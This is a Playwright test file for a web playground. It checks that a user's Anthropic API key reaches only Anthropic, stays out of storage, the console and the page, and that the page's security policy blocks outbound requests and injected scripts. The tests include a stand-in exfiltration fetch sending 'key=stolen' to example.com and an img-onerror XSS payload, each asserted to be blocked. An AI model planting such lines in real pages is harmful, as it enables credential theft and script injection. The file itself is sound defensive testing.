import type { Page } from "@playwright/test";
import { expect, test } from "./playground.ts";

const KEY = "sk-ant-a-secret";
const say = (text: string) => ({ blocks: [{ text }] });
const stored = (page: Page) => page.evaluate(() => JSON.stringify([{ ...localStorage }, { ...sessionStorage }, document.cookie, location.href]));

test("the key goes to Anthropic, and stays out of storage, the console and the page", async ({ playground, page, claude }) => {
  const holders = new Set<string>();
  const printed: string[] = [];
  page.on("request", (request) => {
    if (JSON.stringify([request.url(), request.headers(), request.postData()]).includes(KEY)) holders.add(new URL(request.url()).host);
  });
  page.on("console", (message) => printed.push(message.text()));
  claude.willAnswer(say("Hello."));

  await playground.ask("Hello");
  await playground.giveKey(KEY);
  await expect(playground.conversation).toContainText("Hello.");

  expect(claude.received[0].key).toBe(KEY);
  expect([...holders]).toEqual(["api.anthropic.com"]);
  expect(await stored(page)).not.toContain(KEY);
  expect(await page.content()).not.toContain(KEY);
  expect(printed.join("\n")).not.toContain(KEY);

  await playground.open();
  await playground.ask("Hello again");
  await expect(playground.connect).toBeVisible();
});

test("a kept key is there after a reload, until the person removes it", async ({ playground, page, claude }) => {
  claude.willAnswer(say("First."), say("Second."));
  await playground.ask("One");
  await playground.giveKey(KEY, { keep: true });
  await expect(playground.conversation).toContainText("First.");

  await playground.open();
  await playground.ask("Two");
  await expect(playground.conversation).toContainText("Second.");

  await page.getByRole("button", { name: "Connection" }).click();
  await page.getByRole("button", { name: "Disconnect Anthropic" }).click();
  await expect(page.getByRole("button", { name: "Connect Claude or GPT" })).toBeVisible();
  expect(await stored(page)).not.toContain(KEY);
});

test("the page cannot send anything to another site", async ({ playground, page }) => {
  const blocked = await page.evaluate(async () => {
    const violation = new Promise<string>((resolve) => document.addEventListener("securitypolicyviolation", (event) => resolve(event.effectiveDirective), { once: true }));
    await fetch("https://example.com/?key=stolen", { mode: "no-cors" }).catch(() => {});
    return violation;
  });
  expect(blocked).toBe("connect-src");
  await expect(playground.parts).toHaveCount(5);
});

test("a script that gets into the page does not run", async ({ playground, page }) => {
  const result = await page.evaluate(() => {
    const holder = document.createElement("div");
    holder.innerHTML = '<img src="data:," onerror="window.hacked = true">';
    const script = document.createElement("script");
    script.textContent = "window.hacked = true";
    document.body.append(holder, script);
    return new Promise((resolve) => setTimeout(() => resolve((window as { hacked?: boolean }).hacked ?? false), 300));
  });
  expect(result).toBe(false);
  await expect(playground.parts).toHaveCount(5);
});
